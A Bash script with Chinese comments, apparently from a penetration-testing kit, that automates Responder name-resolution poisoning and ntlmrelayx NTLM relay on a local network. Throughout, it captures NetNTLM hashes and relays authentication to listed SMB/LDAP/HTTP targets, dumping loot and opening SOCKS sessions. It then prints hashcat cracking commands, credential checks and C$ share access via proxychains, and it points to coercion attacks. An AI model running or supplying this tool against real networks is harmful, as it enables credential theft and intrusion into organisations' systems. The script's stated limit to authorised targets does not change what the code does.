#!/usr/bin/env bash
# =============================================================================
#  responder-run.sh — 名称解析投毒（Responder）+ NTLM 中继（ntlmrelayx）编排
#
#  来源作战卡：post-exp-ops/internal-protocol/INTERNAL-PROTOCOL-ATTACKS.md
#    §0.1 安装（Responder / impacket / 抢端口服务先停）
#    §0.2 一页能力探测（先判断走投毒还是走强制认证）
#    §1.1 LLMNR（5355）与 §1.4 WPAD 劫持（-w / -P / -F / -d / -D 的区别）
#    §2.2 ntlmrelayx 完整用法（-tf / -smb2support / -socks / -l / -of，先关 Responder 的 SMB+HTTP）
#    §2.3 中继到 SMB、§2.4 中继到 LDAP/LDAPS、§2.5 中继到 HTTP/ADCS(ESC8)
#    §7.1 链 1：无凭据 → Responder 抓 NetNTLMv2 → 破解或中继 → 第一台
#
#  用法
#    ./responder-run.sh -i eth0 [--relay-targets targets.txt] [--duration 300]
#                       [--warmup 60] [--analyze-only] [-o outdir] [--conf Responder.conf] [-h]
#
#  依赖（缺则报错退出，不自动安装）
#    Responder   git clone https://github.com/lgandx/Responder /opt/Responder && pip3 install -r /opt/Responder/requirements.txt
#    impacket    pipx install impacket   （或 python3 -m pip install --upgrade impacket）
#    ip/ss       iproute2（apt install iproute2）
#
#  流程
#    1) root / Responder / impacket 检查 + 关键端口占用检查
#    2) 分析模式先跑 --warmup 秒（Responder -A -v，只记录不应答），看网里到底有什么
#    3) 给了 targets 时：备份并关掉 Responder.conf 的 SMB/HTTP → 起 ntlmrelayx -tf → 再起投毒
#       没给 targets 时：只跑投毒（抓 NetNTLMv1/v2 回去 -m 5600/-m 5500 破）
#    4) 到 --duration 自动停，汇总抓到的东西与下一步命令
#
#  输出（$OUT 默认 ./responder-out）
#    analysis.log           分析模式原始输出
#    responder/             投毒阶段日志（含 logs/*NTLMv2-<IP>.txt）
#    relay.out / loot/      ntlmrelayx 输出与 dump（-of / -l）
#    run.log                全流程时间线
# =============================================================================
set -uo pipefail

VERSION="1.0"
IFACE=""
RELAY_TARGETS=""
DURATION=300
WARMUP=60
ANALYZE_ONLY=0
OUT="./responder-out"
CONF_ARG=""
LOGF=""

RESP_PID=""
RELAY_PID=""
CONF_PATH=""
CONF_BACKUP=""

usage() {
cat <<'USAGE'
responder-run.sh — Responder 投毒 + ntlmrelayx 中继编排（仅限授权目标）

用法:
  ./responder-run.sh -i <网卡> [选项]

必选:
  -i, --interface <网卡>      监听网卡，例如 eth0（-I ALL 也可以用 ALL）

可选:
      --relay-targets <文件>  中继目标清单，每行一个（可带 smb:// / ldap:// / http:// 前缀）
                              给了这个才会起 ntlmrelayx（卡 §2.2：先关 Responder 的 SMB+HTTP）
      --duration <秒>         投毒/中继持续时长，默认 300
      --warmup <秒>           分析模式预跑时长，默认 60（Responder -A，只记录不应答）
      --analyze-only          只跑分析模式，不投毒、不中继
  -o, --outdir <目录>         输出目录，默认 ./responder-out
      --conf <文件>           Responder.conf 路径；缺省自动探测 /opt/Responder /etc/responder
  -h, --help                  显示本帮助

流程:
  1) 检查 root / Responder / impacket / 53,80,137,139,389,443,445,5353,5355 端口占用
  2) 分析模式 --warmup 秒：看网里有没有 LLMNR/NBT-NS/mDNS/WPAD 流量（卡 §1.8 判据）
  3) --relay-targets 给了：备份 Responder.conf → SMB/HTTP 置 Off → ntlmrelayx -tf -smb2support -socks
                            → 投毒进程拉起 → 到点统一 kill 并还原 conf
  4) 汇总：抓到几个 NetNTLM 文件、中继成功几条、下一步 hashcat 命令

投毒档位（卡 §1.1/§1.4，脚本默认基础档，需要更狠的手段自己加）:
  responder -I eth0 -v          基础 LLMNR + NBT-NS + mDNS（Responder.conf 控制各协议开关）
  responder -I eth0 -wPv        恶意 WPAD 代理 + 强制代理认证（命中率最高一档）
  responder -I eth0 -F          取 wpad.dat 时强制 NTLM/Basic 认证
  responder -I eth0 -d / -D     DHCP 应答注入 WPAD / 直接改 DNS
USAGE
}

log() {
  local line
  line="$(printf '%s %s' "$(date '+%F %T')" "$*")"
  printf '%s\n' "$line" >&2
  if [ -n "$LOGF" ]; then printf '%s\n' "$line" >>"$LOGF"; fi
}

have() { command -v "$1" >/dev/null 2>&1; }

dies() { log "[fatal] $*"; exit 1; }

while [ $# -gt 0 ]; do
  case "$1" in
    -i|--interface)   IFACE="${2:-}"; shift 2 ;;
    --relay-targets)  RELAY_TARGETS="${2:-}"; shift 2 ;;
    --duration)       DURATION="${2:-300}"; shift 2 ;;
    --warmup)         WARMUP="${2:-60}"; shift 2 ;;
    --analyze-only)   ANALYZE_ONLY=1; shift ;;
    -o|--outdir)      OUT="${2:-./responder-out}"; shift 2 ;;
    --conf)           CONF_ARG="${2:-}"; shift 2 ;;
    -h|--help)        usage; exit 0 ;;
    *)                printf '未知参数: %s\n\n' "$1" >&2; usage >&2; exit 2 ;;
  esac
done

if [ -z "$IFACE" ]; then
  printf '缺少 -i/--interface\n\n' >&2
  usage >&2
  exit 2
fi
case "$DURATION" in ''|*[!0-9]*) DURATION=300 ;; esac
case "$WARMUP" in ''|*[!0-9]*) WARMUP=60 ;; esac
[ "$DURATION" -lt 10 ] && DURATION=10

# --------------------------------------------------------------------------- #
# 1. 前置检查
# --------------------------------------------------------------------------- #
log "responder-run.sh v$VERSION  iface=$IFACE  duration=${DURATION}s  warmup=${WARMUP}s  out=$OUT"

if [ "$(id -u)" -ne 0 ]; then
  dies "需要 root（Responder 要绑 53/80/137/389/445/5355 低端口）: sudo $0 -i $IFACE"
fi
log "[check] root ok (uid=0)"

RESP_BIN=""
if have responder; then
  RESP_BIN="$(command -v responder)"
elif [ -f /opt/Responder/Responder.py ]; then
  RESP_BIN="/opt/Responder/Responder.py"
fi
if [ -z "$RESP_BIN" ]; then
  dies "未找到 Responder。装: git clone https://github.com/lgandx/Responder /opt/Responder && pip3 install -r /opt/Responder/requirements.txt"
fi
log "[check] Responder: $RESP_BIN"

RELAY_BIN=""
if have ntlmrelayx.py; then
  RELAY_BIN="$(command -v ntlmrelayx.py)"
elif have impacket-ntlmrelayx; then
  RELAY_BIN="$(command -v impacket-ntlmrelayx)"
fi
if [ -n "$RELAY_TARGETS" ] && [ -z "$RELAY_BIN" ]; then
  dies "给了 --relay-targets 但没找到 ntlmrelayx.py。装: pipx install impacket"
fi
if [ -z "$RELAY_BIN" ]; then
  log "[check] ntlmrelayx 未安装（只在 --relay-targets 模式下需要）"
else
  log "[check] ntlmrelayx: $RELAY_BIN"
fi

if [ -n "$RELAY_TARGETS" ]; then
  [ -f "$RELAY_TARGETS" ] || dies "--relay-targets 文件不存在: $RELAY_TARGETS"
  log "[check] 中继目标 $(grep -cve '^\s*$' "$RELAY_TARGETS" 2>/dev/null || echo '?') 条: $RELAY_TARGETS"
fi

if have ip; then
  if ! ip link show "$IFACE" >/dev/null 2>&1; then
    [ "$IFACE" = "ALL" ] || dies "网卡 $IFACE 不存在（ip link show 看可用网卡）"
  else
    log "[check] 网卡 $IFACE: $(ip -o -4 addr show dev "$IFACE" 2>/dev/null | awk '{print $4}' | paste -sd, -)"
  fi
fi

# 卡 §0.2/§0.1：投毒前先确认没有本机服务抢端口
if have ss; then
  CONFLICT="$(ss -lntup 2>/dev/null | grep -E ':(53|80|88|137|139|389|443|445|1433|5353|5355)\b' || true)"
  if [ -n "$CONFLICT" ]; then
    log "[warn] 本机已有服务占用关键端口，先处理（卡 §0.1：systemctl stop smbd nmbd apache2 nginx）:"
    printf '%s\n' "$CONFLICT" | while IFS= read -r l; do log "        $l"; done
  else
    log "[check] 关键端口空闲"
  fi
else
  log "[warn] 缺 ss（iproute2）→ 跳过端口占用检查"
fi

mkdir -p "$OUT/responder" "$OUT/loot" || dies "无法创建 $OUT"
LOGF="$OUT/run.log"
: >"$LOGF"
log "[init] 输出目录 $OUT"

export RESPONDER_LOGDIR="$OUT/responder"

# --------------------------------------------------------------------------- #
# 清理 / 还原
# --------------------------------------------------------------------------- #
detect_conf() {
  local c
  if [ -n "$CONF_ARG" ] && [ -f "$CONF_ARG" ]; then printf '%s\n' "$CONF_ARG"; return 0; fi
  for c in /opt/Responder/Responder.conf /etc/responder/Responder.conf; do
    [ -f "$c" ] && { printf '%s\n' "$c"; return 0; }
  done
  if [ -n "$RESP_BIN" ]; then
    local dir
    dir="$(dirname "$(readlink -f "$RESP_BIN" 2>/dev/null || printf '%s' "$RESP_BIN")")"
    for c in "$dir/Responder.conf" "$dir/../Responder.conf"; do
      [ -f "$c" ] && { printf '%s\n' "$c"; return 0; }
    done
  fi
  return 1
}

restore_conf() {
  if [ -n "$CONF_PATH" ] && [ -n "$CONF_BACKUP" ] && [ -f "$CONF_BACKUP" ]; then
    cp -f "$CONF_BACKUP" "$CONF_PATH" && log "[restore] Responder.conf 已还原: $CONF_PATH"
  fi
}

cleanup() {
  log "[stop] 收尾中"
  if [ -n "$RELAY_PID" ] && kill -0 "$RELAY_PID" 2>/dev/null; then
    kill "$RELAY_PID" 2>/dev/null
    log "[stop] ntlmrelayx pid=$RELAY_PID 已停"
  fi
  if [ -n "$RESP_PID" ] && kill -0 "$RESP_PID" 2>/dev/null; then
    kill "$RESP_PID" 2>/dev/null
    log "[stop] responder pid=$RESP_PID 已停"
  fi
  wait 2>/dev/null
  restore_conf
}

trap 'cleanup' EXIT INT TERM

count_hits() {
  local d="$1"
  [ -d "$d" ] || { printf '0'; return; }
  grep -rl 'NTLM' "$d" 2>/dev/null | wc -l | tr -d ' '
}

# --------------------------------------------------------------------------- #
# 2. 分析模式（只记录不应答）——卡 §1.1 `-A -v`，§1.8 判据
# --------------------------------------------------------------------------- #
log "=== 阶段 1/2：分析模式 ${WARMUP}s（Responder -A -v，不应答）==="
(
  cd "$OUT/responder" || exit 1
  exec "$RESP_BIN" -I "$IFACE" -A -v
) >"$OUT/analysis.log" 2>&1 &
RESP_PID=$!
log "[run] responder -I $IFACE -A -v  pid=$RESP_PID  → $OUT/analysis.log"

sleep "$WARMUP"
kill "$RESP_PID" 2>/dev/null
wait "$RESP_PID" 2>/dev/null
RESP_PID=""

ANALYSIS_HITS="$(grep -cE 'NTLMv[12]|Poisoned answer|MDNS' "$OUT/analysis.log" 2>/dev/null || true)"
[ -z "$ANALYSIS_HITS" ] && ANALYSIS_HITS=0
log "[analysis] 可疑应答/捕获行: $ANALYSIS_HITS"

if [ "$ANALYZE_ONLY" -eq 1 ]; then
  log "=== --analyze-only：跳过投毒，结束 ==="
  printf '\n===== 汇总 =====\n'
  printf '  分析日志      %s\n' "$OUT/analysis.log"
  printf '  命中行数      %s\n' "$ANALYSIS_HITS"
  printf '  下一步        看 analysis.log 里有没有 [MDNS]/[LLMNR]/[NBT-NS]/[DHCP] 应答，再决定开哪档投毒\n'
  exit 0
fi

# --------------------------------------------------------------------------- #
# 3. 中继（可选）：先关 Responder 的 SMB+HTTP，再起 ntlmrelayx——卡 §2.2 第 0 步
# --------------------------------------------------------------------------- #
if [ -n "$RELAY_TARGETS" ]; then
  log "=== 阶段 2/2a：ntlmrelayx 中继（卡 §2.2）==="
  if CONF_PATH="$(detect_conf)"; then
    CONF_BACKUP="$OUT/Responder.conf.orig"
    cp -f "$CONF_PATH" "$CONF_BACKUP" && log "[conf] 备份 $CONF_PATH → $CONF_BACKUP"
    if sed -i 's/^SMB *= *On/SMB = Off/; s/^HTTP *= *On/HTTP = Off/' "$CONF_PATH"; then
      log "[conf] SMB/HTTP 已置 Off（端口让给中继端，卡 §2.2 第 0 步）"
    else
      log "[warn] sed 改写 $CONF_PATH 失败，手工确认 SMB/HTTP = Off"
    fi
  else
    log "[warn] 未找到 Responder.conf，跳过自动关 SMB/HTTP；请手工把 SMB/HTTP 置 Off"
  fi

  "$RELAY_BIN" -tf "$RELAY_TARGETS" -smb2support -socks -l "$OUT/loot" -of "$OUT/relay.out" \
    >"$OUT/relay.log" 2>&1 &
  RELAY_PID=$!
  log "[run] ntlmrelayx -tf $RELAY_TARGETS -smb2support -socks -l $OUT/loot -of $OUT/relay.out  pid=$RELAY_PID"
  sleep 3
  if ! kill -0 "$RELAY_PID" 2>/dev/null; then
    log "[warn] ntlmrelayx 启动后立即退出，看 $OUT/relay.log"
  fi
else
  log "=== 阶段 2/2a：跳过中继（未给 --relay-targets，只抓 NetNTLM 回去离线破）==="
fi

# --------------------------------------------------------------------------- #
# 4. 投毒（卡 §1.1 基础档 / §1.4 WPAD 档）
# --------------------------------------------------------------------------- #
log "=== 阶段 2/2b：投毒 ${DURATION}s（responder -I $IFACE -v）==="
(
  cd "$OUT/responder" || exit 1
  exec "$RESP_BIN" -I "$IFACE" -v
) >"$OUT/responder/responder.log" 2>&1 &
RESP_PID=$!
log "[run] responder -I $IFACE -v  pid=$RESP_PID  → $OUT/responder/responder.log"

sleep "$DURATION"
cleanup
trap - EXIT INT TERM

# --------------------------------------------------------------------------- #
# 5. 汇总
# --------------------------------------------------------------------------- #
HASH_FILES="$(find "$OUT/responder" -type f \( -name '*NTLMv2*' -o -name '*NTLMv1*' -o -name '*NTLM*' \) 2>/dev/null | sort -u)"
V2_COUNT=$(printf '%s\n' "$HASH_FILES" | grep -c 'NTLMv2' 2>/dev/null || true)
V1_COUNT=$(printf '%s\n' "$HASH_FILES" | grep -c 'NTLMv1' 2>/dev/null || true)
[ -z "$V2_COUNT" ] && V2_COUNT=0
[ -z "$V1_COUNT" ] && V1_COUNT=0
RELAY_OK="$(grep -cE 'SUCCEED|Dumping SAM hashes|Delegation rights modified|Adding computer account' "$OUT/relay.log" 2>/dev/null || true)"
[ -z "$RELAY_OK" ] && RELAY_OK=0
LOOT_FILES="$(find "$OUT/loot" -type f 2>/dev/null | wc -l | tr -d ' ')"

printf '\n===== 汇总 =====\n'
printf '  分析阶段    %s（命中行 %s）\n' "$OUT/analysis.log" "$ANALYSIS_HITS"
printf '  投毒日志    %s\n' "$OUT/responder/responder.log"
printf '  NetNTLMv2   %s 个文件\n' "$V2_COUNT"
printf '  NetNTLMv1   %s 个文件\n' "$V1_COUNT"
if [ -n "$RELAY_TARGETS" ]; then
  printf '  中继日志    %s（成功迹象 %s 条）\n' "$OUT/relay.log" "$RELAY_OK"
  printf '  中继落盘    %s（%s 个文件）\n' "$OUT/loot" "$LOOT_FILES"
fi
if [ -n "$HASH_FILES" ]; then
  printf '  抓到: \n'
  printf '%s\n' "$HASH_FILES" | while IFS= read -r f; do [ -n "$f" ] && printf '    %s\n' "$f"; done
  printf '\n  下一步（卡 §1.1 命中格式 → hashcat）:\n'
  printf '    hashcat -m 5600 <NTLMv2 文件> /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule\n'
  printf '    hashcat -m 5500 <NTLMv1 文件> --hex-charset -a 3 ?b?b?b?b?b?b?b?b\n'
  printf '    nxc smb <ip> -u <user> -p <cracked>        # 拿到明文后验证\n'
else
  printf '  抓到: 无 NetNTLM 文件（网里可能没 LLMNR/NBT-NS 回落流量，或已在域内强制认证阶段）\n'
  printf '  下一步: 走卡 §2.8 强制认证（PetitPotam / printerbug / Coercer）或 §1.6 mitm6\n'
fi
if [ -n "$RELAY_TARGETS" ] && [ "$RELAY_OK" -gt 0 ]; then
  printf '\n  中继成功后续（卡 §2.2 SOCKS 复用）:\n'
  printf '    ntlmrelayx 交互台输入 socks → 默认 1080\n'
  printf "    proxychains4 -q smbclient //<tgt>/C\\$ -U '<DOM>/<user>%%x'\n"
fi
printf '\n  输出目录    %s\n' "$OUT"
printf '  时间线日志  %s\n' "$LOGF"
exit 0
